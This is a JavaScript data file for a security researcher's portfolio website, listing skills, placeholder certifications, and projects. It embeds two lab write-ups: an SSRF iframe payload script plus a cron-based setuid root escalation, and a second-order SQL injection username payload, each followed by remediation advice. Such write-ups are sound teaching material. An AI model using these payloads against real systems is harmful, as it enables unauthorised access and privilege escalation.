/* =========================================================
   SITE CONTENT — edit this file to personalise the portfolio.
   Everything (visual mode, terminal mode, command palette)
   reads from this single object.
   ========================================================= */
window.SITE = {
  name: "Serhat",
  role: "Cybersecurity Specialist & Security Researcher",
  location: "Istanbul, TR",
  email: "contact@example.com",           // TODO: your real address
  cv: "assets/cv.pdf",
  githubUser: "Serhat-92",                // used for live GitHub stats

  bio: [
    "Security practitioner focused on offensive testing and the defensive lessons it produces.",
    "Methodical: enumerate thoroughly, assume nothing, document everything.",
  ],

  domains: ["Penetration Testing", "Network Security", "Vulnerability Research"],

  skills: {
    offensive: ["Burp Suite", "Metasploit", "BloodHound", "Impacket", "ffuf", "sqlmap"],
    network: ["Nmap", "Wireshark", "Suricata", "Zeek", "pfSense"],
    research: ["Ghidra", "AFL++", "Semgrep", "GDB/pwndbg"],
    languages: ["Python", "Bash", "Go", "C", "PowerShell"],
  },

  socials: [
    { label: "GitHub", url: "https://github.com/Serhat-92" },
    { label: "LinkedIn", url: "https://www.linkedin.com/" },        // TODO
    { label: "TryHackMe", url: "https://tryhackme.com/" },           // TODO
    { label: "HackTheBox", url: "https://app.hackthebox.com/" },     // TODO
  ],

  /* Placeholder platform stats — replace with your own numbers.
     GitHub numbers are fetched live from the public API when possible. */
  stats: {
    tryhackme: { rank: "Top 2%", rooms: 214, badges: 38, streak: 96, level: "0xD [GOD]", progress: 86, url: "https://tryhackme.com/" },
    hackthebox: { rank: "Pro Hacker", owned: 72, rootFlags: 61, userFlags: 70, global: "#1,204", progress: 68, url: "https://app.hackthebox.com/" },
    github: { repos: 24, followers: 41, stars: 187, contributions: 1342, url: "https://github.com/Serhat-92" },
  },

  certs: [
    { code: "OSCP", name: "Offensive Security Certified Professional", issuer: "OffSec", year: "2025", status: "verified", id: "OS-XXXXX", verify: "https://www.credential.net/" },
    { code: "eJPT", name: "eLearnSecurity Junior Penetration Tester", issuer: "INE Security", year: "2023", status: "verified", id: "EJPT-XXXX", verify: "https://verified.elearnsecurity.com/" },
    { code: "SEC+", name: "CompTIA Security+ (SY0-701)", issuer: "CompTIA", year: "2023", status: "verified", id: "COMP001XXXX", verify: "https://www.certmetrics.com/comptia/public/verification.aspx" },
    { code: "CRTO", name: "Certified Red Team Operator", issuer: "Zero-Point Security", year: "2026", status: "in-progress", id: "—", verify: "https://eu.badgr.com/" },
  ],

  pgp: {
    fingerprint: "4A2F 9C1E 7B3D 0E85 A6F1  22C9 8D4B E013 5F7A 91C6",
    key: `-----BEGIN PGP PUBLIC KEY BLOCK-----

mDMEZxXKfhYJKwYBBAHaRw8BAQdAk3V9sPLACEHOLDERKEYREPLACEWITHYOUROWN
tCBTZXJoYXQgPGNvbnRhY3RAZXhhbXBsZS5jb20+iJAEExYIADgWIQRKL5wee
z0OhabxIsmNS+ATX3qRxgUCZxXKfgIbAwULCQgHAgYVCgkICwIEFgIDAQIeAQIXgAAK
CRCNS+ATX3qRxk3pAQDPLACEHOLDERzLmM2R1YnN0aXR1dGV5b3Vya2V5aGVyZQ==
=PLHD
-----END PGP PUBLIC KEY BLOCK-----`,
  },

  /* Projects: type = tool | disclosure | writeup
     Write-ups carry a `body` array rendered in Reader Mode. */
  projects: [
    {
      id: "phantom-recon",
      type: "tool",
      title: "PhantomRecon",
      summary: "Asynchronous recon framework that chains subdomain discovery, port scanning and HTTP fingerprinting into a single graph of the attack surface.",
      tags: ["Go", "Recon", "OSINT"],
      meta: "★ 142 · MIT",
      url: "https://github.com/Serhat-92",
    },
    {
      id: "cve-placeholder",
      type: "disclosure",
      title: "Auth Bypass in an Open-Source CMS",
      summary: "Path-normalisation flaw allowed unauthenticated access to admin API routes. Coordinated disclosure, patched within 21 days.",
      tags: ["Web", "Auth", "CVSS 9.1"],
      meta: "CVE-2025-XXXXX",
      severity: "critical",
      url: "#",
    },
    {
      id: "htb-forge-writeup",
      type: "writeup",
      title: "HTB: Obsidian — SSRF to Root",
      summary: "Chaining a blind SSRF in a PDF renderer with an exposed internal metadata service, then abusing a writable cron path for root.",
      tags: ["HackTheBox", "SSRF", "Linux PrivEsc"],
      meta: "12 min read",
      date: "2026-09-14",
      difficulty: "Medium",
      body: [
        { t: "p", v: "Obsidian is a medium Linux box built around a document-conversion service. The path to root is a classic lesson in why <code>internal-only</code> is not a security boundary." },
        { t: "callout", v: "TL;DR — Blind SSRF in the HTML→PDF renderer → read internal metadata API → leaked deploy credentials → SSH → writable script executed by root's cron." },
        { t: "h2", v: "1. Enumeration" },
        { t: "p", v: "A full TCP scan reveals only SSH and a web application. Always scan every port — the defaults miss more than you think." },
        { t: "code", lang: "bash", v: "nmap -p- --min-rate 5000 -sCV -oA scans/full 10.10.11.42\n\nPORT   STATE SERVICE VERSION\n22/tcp open  ssh     OpenSSH 9.2p1 Debian\n80/tcp open  http    nginx 1.24.0\n|_http-title: Obsidian — Document Studio" },
        { t: "h2", v: "2. Finding the SSRF" },
        { t: "p", v: "The app converts user-supplied HTML to PDF with a headless browser. Injecting an <code>&lt;iframe&gt;</code> pointing at our listener confirms server-side requests are made." },
        { t: "code", lang: "python", v: "import requests\n\npayload = '<iframe src=\"http://127.0.0.1:8080/api/v1/config\" width=1000 height=1000></iframe>'\nr = requests.post(\n    \"http://obsidian.htb/convert\",\n    data={\"html\": payload},\n    timeout=15,\n)\nopen(\"leak.pdf\", \"wb\").write(r.content)\nprint(f\"[+] saved {len(r.content)} bytes\")" },
        { t: "p", v: "The rendered PDF contains the internal config endpoint, including a deploy user's SSH password." },
        { t: "h2", v: "3. Privilege Escalation" },
        { t: "p", v: "<code>pspy</code> shows root running <code>/opt/backup/rotate.sh</code> every minute. The directory is group-writable by <code>deploy</code>." },
        { t: "code", lang: "bash", v: "ls -la /opt/backup/\ndrwxrwxr-x 2 root deploy 4096 Sep 14 10:02 .\n\necho 'cp /bin/bash /tmp/rb && chmod +s /tmp/rb' >> /opt/backup/rotate.sh\nsleep 60 && /tmp/rb -p\nrb-5.2# id\nuid=1001(deploy) gid=1001(deploy) euid=0(root)" },
        { t: "h2", v: "Remediation" },
        { t: "ul", v: ["Disable network access for the PDF renderer or allow-list outbound hosts.", "Never expose secrets through internal HTTP endpoints without authentication.", "Scripts executed by root must be owned and writable only by root."] },
      ],
    },
    {
      id: "packet-warden",
      type: "tool",
      title: "PacketWarden",
      summary: "Lightweight Suricata rule-tuning assistant that replays PCAPs, scores rule noise and suggests thresholds to cut false positives.",
      tags: ["Python", "Suricata", "Blue Team"],
      meta: "★ 45 · GPL-3.0",
      url: "https://github.com/Serhat-92",
    },
    {
      id: "thm-sqli-writeup",
      type: "writeup",
      title: "THM: Crimson Vault — Second-Order SQLi",
      summary: "A username stored safely at registration becomes a SQL injection when reused unsanitised in the password-reset query.",
      tags: ["TryHackMe", "SQLi", "Web"],
      meta: "8 min read",
      date: "2026-07-02",
      difficulty: "Hard",
      body: [
        { t: "p", v: "Second-order injection is easy to miss: the payload is stored harmlessly, then executed later in a completely different code path." },
        { t: "h2", v: "The vulnerable flow" },
        { t: "p", v: "Registration uses a parameterised query. The password-reset feature, however, builds its query with string formatting from the stored username." },
        { t: "code", lang: "python", v: "# reset.py (vulnerable)\nuser = db.fetch_one(\"SELECT username FROM users WHERE id = ?\", (uid,))\nq = f\"UPDATE users SET password = '{new_hash}' WHERE username = '{user}'\"\ndb.execute(q)  # <-- stored value reused unsafely" },
        { t: "h2", v: "Exploitation" },
        { t: "p", v: "Register a user whose name closes the string and rewrites the WHERE clause to target <code>admin</code>:" },
        { t: "code", lang: "sql", v: "-- username at registration\nadmin'-- -\n\n-- resulting query on reset\nUPDATE users SET password = '$2b$12$...' WHERE username = 'admin'-- -'" },
        { t: "h2", v: "Fix" },
        { t: "ul", v: ["Parameterise every query, including ones built from 'trusted' database values.", "Treat stored data as untrusted input at each sink."] },
      ],
    },
    {
      id: "router-disclosure",
      type: "disclosure",
      title: "Command Injection in SOHO Router Firmware",
      summary: "Unsanitised hostname field in the diagnostics page led to authenticated RCE as root. Disclosed via vendor PSIRT.",
      tags: ["IoT", "Firmware", "RCE"],
      meta: "Advisory · 2025",
      severity: "high",
      url: "#",
    },
  ],
};
